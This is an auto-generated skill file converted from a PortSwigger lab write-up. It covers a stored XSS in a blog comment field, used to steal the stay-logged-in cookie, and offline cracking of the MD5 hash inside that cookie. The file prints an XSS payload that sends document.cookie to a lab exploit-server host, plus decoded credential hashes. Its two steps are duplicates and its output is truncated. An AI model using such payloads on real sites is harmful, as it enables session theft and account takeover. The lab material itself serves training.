---
id: challenge-offline-password-cracking-9fc764
name: Offline password cracking
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Offline password cracking! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [offline password cracking, xss, unknown, offline, password, cracking]
tools: [burpsuite, john]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-0d319566ab88
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Offline password cracking

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-0d319566ab88.json` (`TECH-D1B7D22FBB1F7917`)
**Source validation:** `imported`

## When to use

- Offline password cracking
- xss
- Unknown

## Steps

### 1. Exploitation

Login page: Login as user wiener: Burp Suite HTTP history: As you can see, we have a new cookie called stay-logged-in. In the previous lab, we found that this cookie is encoded in base64, and the format is :: Home page: Let's look at one of those posts: In the bottom of the post, users can leave a comment. Let's try to trigger a XSS payload: Can confirm the Comment field is vulnerable to stored XSS. Armed with above information, we can steal users' cookies via the exploit server! Exploit server Documented artifact: alert(document.domain)

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# echo "d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw" | base64 -d wiener:51dc30ddc473d43a6011e9ebba6ca770 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# echo "Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz" | base64 -d carlos:26323c16d5f4dabff3bb136f2460a943 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# echo -n "carlos:26323c16d5f4dabff3bb136f2460a943" > carlos.hash ┌──(root🌸siunam)-[~/c

### 2. Exploitation (command 2)

Login page: Login as user wiener: Burp Suite HTTP history: As you can see, we have a new cookie called stay-logged-in. In the previous lab, we found that this cookie is encoded in base64, and the format is :: Home page: Let's look at one of those posts: In the bottom of the post, users can leave a comment. Let's try to trigger a XSS payload: Can confirm the Comment field is vulnerable to stored XSS. Armed with above information, we can steal users' cookies via the exploit server! Exploit server Documented artifact: document.location="https://exploit-0a5a00bf04bcabbec18d021e016f00be.exploit-server.net/exploit?" + document.cookie

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# echo "d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw" | base64 -d wiener:51dc30ddc473d43a6011e9ebba6ca770 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# echo "Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz" | base64 -d carlos:26323c16d5f4dabff3bb136f2460a943 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Authentication] └─# echo -n "carlos:26323c16d5f4dabff3bb136f2460a943" > carlos.hash ┌──(root🌸siunam)-[~/c

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
